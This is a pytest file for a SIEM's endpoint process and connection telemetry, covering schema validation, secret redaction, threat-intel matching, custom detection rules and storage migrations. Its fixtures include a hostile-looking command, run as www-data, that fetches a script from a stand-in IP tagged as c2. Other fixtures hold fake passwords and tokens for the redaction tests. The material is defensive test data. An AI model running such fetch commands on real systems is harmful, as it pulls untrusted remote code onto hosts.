"""Endpoint process and connection telemetry, server side (docs/process-telemetry.md): the event schema, the processor handlers, the typed tables (migration 032) and the writer allow-list.
No database: the live check is backend/tests/process_checks.py."""
import json
import os
import re
import sys
import types

import pytest

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", ".."))
BACKEND = os.path.join(ROOT, "backend")
RULESET = os.path.join(BACKEND, "ruleset", "wazuh-4.14")
for sub in ("common", "processor", "writer"):
    sys.path.insert(0, os.path.join(BACKEND, "services", sub))
from siemcommon import ecsmap, migrate, schema  # noqa: E402
import custom_rules  # noqa: E402

MIGRATION = open(os.path.join(ROOT, "db", "clickhouse", "migrations", "032_process_telemetry.sql")).read()
TS = "2026-11-27T10:00:00Z"


def ev(i, family, payload, **kw):
    e = {"schema_version": "1.0", "event_id": "evt-%s-0000" % i, "family": family, "timestamp": TS, "agent": {"id": "ag-1", "version": "1.6.0"},
         "asset": {"id": "a-host1", "hostname": "host1", "kind": "host"}, "provenance": {"collector": "auditd"}, "payload": payload}
    e.update(kw)
    return e


def proc(**kw):
    p = {"action": "start", "pid": 4242, "ppid": 4100, "exe": "/usr/bin/curl", "cmdline": "curl -s http://198.51.100.4/x.sh", "user": "www-data", "uid": 33, "auid": 1001, "login_user": "alice",
         "parent_exe": "/bin/bash", "source": "auditd", "source_ref": "audit(1795000000.123:456)"}
    p.update(kw)
    return p


def conn(**kw):
    p = {"action": "connect", "direction": "outbound", "proto": "tcp", "src_ip": "10.0.0.5", "src_port": 51234, "dst_ip": "198.51.100.4", "dst_port": 443, "pid": 4242, "name": "curl",
         "user": "www-data", "source": "auditd"}
    p.update(kw)
    return p


# ------------------------------------------------------------------ the event schema
@pytest.fixture(autouse=True)
def repo_schema(monkeypatch):
    """the validator reads /srv/schemas by default; other test files cached it, so point it at the repo copy for every test here"""
    monkeypatch.setattr(schema, "SCHEMA_DIR", os.path.join(BACKEND, "schemas"))
    monkeypatch.setattr(schema, "_validator", None)


@pytest.mark.parametrize("family,payload", [("process", proc()), ("process", {"action": "end", "pid": 4242, "exit_code": 0}), ("network.connection", conn()),
                                            ("network.connection", {"proto": "udp", "direction": "inbound"}), ("network.connection", {"direction": "outbound", "dst_ip": "198.51.100.4", "dst_port": 443})])
def test_valid_endpoint_events_pass_the_schema(family, payload):
    ok, err = schema.validate(ev("x1", family, payload))
    assert err is None and ok["family"] == family


@pytest.mark.parametrize("family,payload,needle", [
    ("process", proc(pid=None), "pid"), ("process", {"action": "start"}, "pid"), ("process", proc(action="spawn"), "action"), ("process", proc(pid=-1), "pid"),
    ("process", proc(sha256="abc"), "sha256"), ("process", proc(source="magic"), "source"), ("process", proc(cmdline="x" * 4097), "cmdline"), ("process", proc(pid="12"), "pid"),
    ("network.connection", conn(direction="sideways"), "direction"), ("network.connection", conn(dst_port=70000), "dst_port"), ("network.connection", {"proto": "tcp"}, "direction"),
    ("network.connection", conn(proto="x" * 9), "proto")])
def test_malformed_endpoint_events_are_rejected_with_a_reason(family, payload, needle):
    payload = {k: v for k, v in payload.items() if v is not None}
    ok, err = schema.validate(ev("x2", family, payload))
    assert ok is None and needle in err, err


def test_unknown_fields_are_ignored_and_existing_families_are_unaffected():
    ok, err = schema.validate(ev("x3", "process", dict(proc(), future_field={"a": 1})))
    assert err is None, "minor versions only ADD optional fields; consumers ignore unknown ones"
    ok, err = schema.validate(ev("x4", "nope", {}))
    assert ok is None
    ok, err = schema.validate(ev("x5", "k8s.audit", {"cluster": "c", "verb": "get"}))
    assert err is None


# ------------------------------------------------------------------ the processor
@pytest.fixture
def processor(monkeypatch):
    saved = {n: sys.modules.pop(n) for n in ("app", "main") if n in sys.modules}
    k = types.ModuleType("siemcommon.kafkautil")
    k.dumps, k.make_consumer, k.make_producer, k.wait_for_kafka = json.dumps, None, None, None
    monkeypatch.setitem(sys.modules, "siemcommon.kafkautil", k)
    monkeypatch.setenv("CH_PROCESSOR_PASSWORD", "unused-password")
    monkeypatch.setenv("WAZUH_RULESET_DIR", RULESET)
    monkeypatch.setenv("SCHEMA_DIR", os.path.join(BACKEND, "schemas"))
    monkeypatch.setattr(schema, "SCHEMA_DIR", os.path.join(BACKEND, "schemas"))
    monkeypatch.setattr(schema, "_validator", None)
    path = list(sys.path)
    sys.path.insert(0, os.path.join(BACKEND, "services", "processor"))
    import main
    yield main
    for n in ("app", "main"):
        sys.modules.pop(n, None)
    sys.modules.update(saved)
    sys.path[:] = path


def handle(main, event, p=None):
    p = p or main.Processor()
    ok, err = schema.validate(event)
    assert err is None, err
    return p, p.handle(ok, schema.utcnow())


def rows(out, table):
    return [r for _, t, r in out if t == table]


def test_a_process_start_is_stored_twice_with_secrets_redacted(processor):
    secret = "curl --password=hunter2 -H 'Authorization: Bearer abcdef0123456789abcdef' http://198.51.100.4/x"
    _, out = handle(processor, ev("p1", "process", proc(cmdline=secret, sha256="A" * 64, parent_cmdline="bash -c 'mysql -u root -pSecretPw1'")))
    (pe,), (e,) = rows(out, "process_events"), rows(out, "events")
    assert e["family"] == "process" and e["process"] == "curl" and e["user"] == "www-data" and e["severity"] == 0 and e["rule_id"] == ""
    blob = json.dumps([pe, e])
    assert "hunter2" not in blob and "abcdef0123456789abcdef" not in blob and "SecretPw1" not in blob, "the processor redacts again, whatever the agent did"
    assert json.loads(e["data"])["pid"] == 4242 and "hunter2" not in e["message"]
    assert pe["name"] == "curl" and pe["parent_name"] == "bash", "names are derived from the paths when the sensor gave none"
    assert pe["sha256"] == "a" * 64 and pe["auid"] == 1001 and pe["login_user"] == "alice" and pe["source"] == "auditd" and pe["source_ref"] == "audit(1795000000.123:456)"
    assert [t for _, t, _ in out].count("assets") == 1


def test_command_lines_keep_user_at_host_evidence_but_lose_the_secret(processor):
    _, out = handle(processor, ev("p0", "process", proc(exe="/usr/bin/ssh", cmdline="sshpass -p 'Pa55w0rd!' ssh bob@db01.example.com 'mysql -pSecretPw1 -e select1'")))
    (pe,), (e,) = rows(out, "process_events"), rows(out, "events")
    assert "bob@db01.example.com" in pe["cmdline"] and "bob@db01.example.com" in e["message"], "user@host is lateral-movement evidence"
    assert "Pa55w0rd" not in pe["cmdline"] + e["message"] + e["data"] and "SecretPw1" not in pe["cmdline"] + e["data"]


def test_defaults_say_not_reported_instead_of_inventing_values(processor):
    _, out = handle(processor, ev("p2", "process", {"action": "start", "pid": 7}))
    (pe,) = rows(out, "process_events")
    assert (pe["uid"], pe["auid"], pe["exit_code"], pe["ppid"], pe["process_guid"], pe["cmdline"], pe["sha256"], pe["source"]) == (4294967295, 4294967295, -1, 0, "", "", "", "other")
    (e,) = rows(out, "events")
    assert e["message"].startswith("process start ? (pid 7)") and json.loads(e["data"]) == {"action": "start", "pid": 7}, "empty values are not stored"


def test_a_process_end_carries_the_exit_code(processor):
    _, out = handle(processor, ev("p3", "process", {"action": "end", "pid": 4242, "exit_code": 137, "name": "curl", "process_guid": "g-1"}))
    (pe,) = rows(out, "process_events")
    assert (pe["action"], pe["exit_code"], pe["process_guid"]) == ("end", 137, "g-1")


def test_a_huge_record_still_fits_the_column_and_stays_valid_json(processor):
    big = "x" * 4096
    _, out = handle(processor, ev("p4", "process", proc(cmdline=big, parent_cmdline=big, cwd="/" + "d" * 1000, exe="/" + "e" * 1000, parent_exe="/" + "f" * 1000)))
    (e,) = rows(out, "events")
    d = json.loads(e["data"])
    assert len(e["data"]) <= 8000 and d["pid"] == 4242 and d.get("truncated"), "long text is shortened and the cut is named, the JSON is never broken"
    (pe,) = rows(out, "process_events")
    assert len(pe["cmdline"]) == 4096, "the typed table keeps the full redacted command line"


def test_a_connection_is_stored_with_addresses_and_checked_against_threat_intel(processor):
    p = processor.Processor()
    p.ioc.lookup = lambda text, ips: [("ip", "198.51.100.4", {"feed": "test-feed", "feed_ts": "t", "confidence": 90, "tags": ["c2"]})] if "198.51.100.4" in (text or "") else []
    _, out = handle(processor, ev("n1", "network.connection", conn()), p)
    (ne,), (e,) = rows(out, "network_events"), rows(out, "events")
    assert (ne["direction"], ne["proto"], ne["src_ip"], ne["src_port"], ne["dst_ip"], ne["dst_port"], ne["pid"], ne["name"], ne["action"]) == ("outbound", "tcp", "10.0.0.5", 51234, "198.51.100.4", 443, 4242, "curl", "connect")
    assert e["src_ip"] == "10.0.0.5" and e["dst_ip"] == "198.51.100.4" and e["process"] == "curl" and e["message"].startswith("connection connect outbound tcp 10.0.0.5:51234 -> 198.51.100.4:443 (curl pid 4242)")
    al = rows(out, "alerts")
    assert len(al) == 1 and al[0]["rule_id"] == "sx-ioc-100" and al[0]["dst_ip"] == "198.51.100.4" and rows(out, "ioc_matches")[0]["field"] == "remote_ip"


def test_a_connection_without_a_protocol_is_stored_without_one_never_guessed(processor):
    _, out = handle(processor, ev("n9", "network.connection", {"action": "connect", "direction": "outbound", "dst_ip": "198.51.100.4", "dst_port": 443, "pid": 5, "source": "auditd"}))
    (ne,), (e,) = rows(out, "network_events"), rows(out, "events")
    assert ne["proto"] == "" and e["message"].startswith("connection connect outbound ?:? -> 198.51.100.4:443") and "proto" not in json.loads(e["data"])


def test_an_inbound_connection_checks_the_remote_which_is_the_source(processor):
    seen = []
    p = processor.Processor()
    p.ioc.lookup = lambda text, ips: seen.append((text, tuple(ips))) or []
    handle(processor, ev("n2", "network.connection", conn(direction="inbound", src_ip="203.0.113.77", dst_ip="10.0.0.5", dst_port=22)), p)
    handle(processor, ev("n3", "network.connection", conn(dst_ip="198.51.100.9")), p)
    assert seen[0][0] == "203.0.113.77" and seen[1][0] == "198.51.100.9"


def test_the_command_line_is_checked_against_threat_intel_too(processor):
    p = processor.Processor()
    p.ioc.lookup = lambda text, ips: [("ip", "198.51.100.4", {"feed": "f", "feed_ts": "t", "confidence": 60, "tags": []})] if "198.51.100.4" in (text or "") else []
    _, out = handle(processor, ev("p5", "process", proc()), p)
    assert rows(out, "ioc_matches") and rows(out, "ioc_matches")[0]["field"] == "command"


def test_a_custom_rule_over_the_new_family_raises_an_alert_end_to_end(processor):
    p = processor.Processor()
    rule = {"format": "kavach-custom-rule/1", "name": "curl piped from a web server user", "severity": 10, "families": ["process"],
            "match": {"all": [{"field": "data.cmdline", "op": "contains", "value": "curl"}, {"field": "user", "op": "equals", "value": "www-data"}]}, "mitre": ["T1059"]}
    p.rules.apply([{"rule_uid": "custom:aaaaaaaa", "kind": "custom", "status": "enabled", "active_version": 1, "revision": 1}], [{"rule_uid": "custom:aaaaaaaa", "version": 1, "content": json.dumps(rule)}])
    _, out = handle(processor, ev("p6", "process", proc()), p)
    al = rows(out, "alerts")
    assert len(al) == 1 and al[0]["source"] == "custom-rule" and al[0]["rule_id"] == "sx-usr-aaaaaaaa" and al[0]["user"] == "www-data"
    assert not rows(handle(processor, ev("p7", "process", proc(user="alice")), p)[1], "alerts"), "a different user does not match"


def test_the_new_families_are_known_to_custom_and_correlation_rules():
    assert "process" in custom_rules.FAMILIES and "network.connection" in custom_rules.FAMILIES
    assert custom_rules.known_field("data.cmdline", ["process"]) == "data" and custom_rules.known_field("data.dst_port", ["network.connection"]) == "data"
    assert custom_rules.known_field("data.cmdline", ["network.connection"]) == "data_other"


# ------------------------------------------------------------------ storage
def columns(table):
    return ecsmap.table_columns(MIGRATION, table)


def test_every_key_the_handlers_write_is_a_real_column_and_every_column_is_written_or_defaulted(processor):
    """the writer inserts with input_format_skip_unknown_fields=1: a misspelt key would be DROPPED SILENTLY, so the keys are checked against the migration"""
    p = processor.Processor()
    _, a = handle(processor, ev("c1", "process", proc(sha256="b" * 64, parent_cmdline="p", session="1", tty="pts/0", integrity="high", exit_code=0, process_guid="g", parent_guid="pg", cwd="/")), p)
    _, b = handle(processor, ev("c2", "network.connection", conn(process_guid="g", exe="/usr/bin/curl", source_ref="r")), p)
    for table, out in (("process_events", a), ("network_events", b)):
        (row,) = rows(out, table)
        cols = columns(table)
        assert not (set(row) - set(cols)), "keys that are not columns: %s" % (set(row) - set(cols))
        no_default = {c for c in cols if c not in row}
        ddl = re.search(r"CREATE TABLE IF NOT EXISTS siem\.%s\s*\((.*?)\)\s*ENGINE" % table, MIGRATION, re.S).group(1)
        assert all(re.search(r"\b%s\s+[^,\n]*DEFAULT" % c, ddl) for c in no_default), "a column the handler never writes and that has no default: %s" % no_default


def test_the_migration_creates_two_replacing_tables_with_their_own_retention():
    assert MIGRATION.count("CREATE TABLE IF NOT EXISTS") == 2 and MIGRATION.count("ReplacingMergeTree(ingest_ts)") == 2 and MIGRATION.count("{{ENDPOINT_RETENTION_DAYS}}") == 2
    assert "{{RETENTION_DAYS}}" not in MIGRATION
    for t in ("process_events", "network_events"):
        ddl = re.search(r"CREATE TABLE IF NOT EXISTS siem\.%s\s*\(.*?\n\)\nENGINE.*?;" % t, MIGRATION, re.S).group(0)
        assert "ORDER BY (asset_id, ts" in ddl and "PARTITION BY toYYYYMM(ts)" in ddl and "bloom_filter" in ddl


@pytest.mark.parametrize("env,expect", [({}, "30"), ({"ENDPOINT_RETENTION_DAYS": "45"}, "45"), ({"ENDPOINT_RETENTION_DAYS": "1"}, "7"), ({"ENDPOINT_RETENTION_DAYS": "99999"}, "3650")])
def test_the_retention_placeholder_is_rendered_and_bounded(monkeypatch, env, expect):
    monkeypatch.delenv("ENDPOINT_RETENTION_DAYS", raising=False)
    for k, v in env.items():
        monkeypatch.setenv(k, v)
    out = migrate.render(MIGRATION)
    assert "{{" not in out and ("INTERVAL %s DAY" % expect) in out


def test_the_writer_stores_the_new_tables_and_the_rollback_drops_exactly_them():
    """read from the source text: importing the writer would need Kafka, and replacing modules here would leak into other test files"""
    text = open(os.path.join(BACKEND, "services", "writer", "main.py")).read()
    allowed = re.search(r"ALLOWED = \{(.*?)\}", text, re.S).group(1)
    assert '"process_events"' in allowed and '"network_events"' in allowed
    down = open(os.path.join(ROOT, "db", "clickhouse", "rollback", "032_process_telemetry.down.sql")).read()
    assert sorted(re.findall(r"DROP TABLE IF EXISTS siem\.(\w+)", down)) == ["network_events", "process_events"]


def test_grants_and_revokes_match_and_never_give_more_than_insert_and_select():
    g = [l for l in open(os.path.join(ROOT, "db", "clickhouse", "grants", "process_telemetry.grant.sql")).read().splitlines() if l.startswith("GRANT")]
    r = [l for l in open(os.path.join(ROOT, "db", "clickhouse", "grants", "process_telemetry.revoke.sql")).read().splitlines() if l.startswith("REVOKE")]
    norm = lambda l, a, b: re.sub(r"\s+", " ", l.replace(a, "").replace(b, "").strip().rstrip(";"))  # noqa: E731
    assert sorted(norm(x, "GRANT ", " TO ") for x in g) == sorted(norm(x, "REVOKE ", " FROM ") for x in r)
    assert all(re.match(r"GRANT (INSERT|SELECT) ON siem\.(process|network)_events TO siem_(writer|api);", x) for x in g)


# ------------------------------------------------------------------ command-line redaction (shared vectors)
from siemcommon.redact import redact_cmdline, redact_text  # noqa: E402
VECTORS = json.load(open(os.path.join(BACKEND, "tests", "cmdline_redaction_vectors.json")))["cases"]


@pytest.mark.parametrize("case", VECTORS, ids=[c["why"][:50] for c in VECTORS])
def test_command_line_redaction_vectors(case):
    out, n = redact_cmdline(case["in"])
    assert out == case["out"], case["why"]
    assert (n > 0) == (case["in"] != case["out"]), "the count says whether anything was redacted"
    assert redact_cmdline(out)[0] == out, "redacting twice changes nothing"


def test_the_log_text_redactor_still_masks_emails_but_command_lines_do_not():
    assert redact_text("contact me@example.com")[0] == "contact [REDACTED:email]"
    assert redact_cmdline("ssh alice@db01.example.com")[0] == "ssh alice@db01.example.com"


def test_redaction_is_fast_on_hostile_input_because_it_runs_on_every_process_event():
    import time
    for s in ("-p" * 2048, "mysql " + "-p " * 1360, "A=" * 2048, "x" * 4096, "--pass " * 585, "https://" + "a:" * 2000 + "@", " -u " + "a" * 4000, "TOKEN=" + "=" * 4000):
        t = time.time()
        redact_cmdline(s)
        assert time.time() - t < 0.25, "slow on %r" % s[:30]
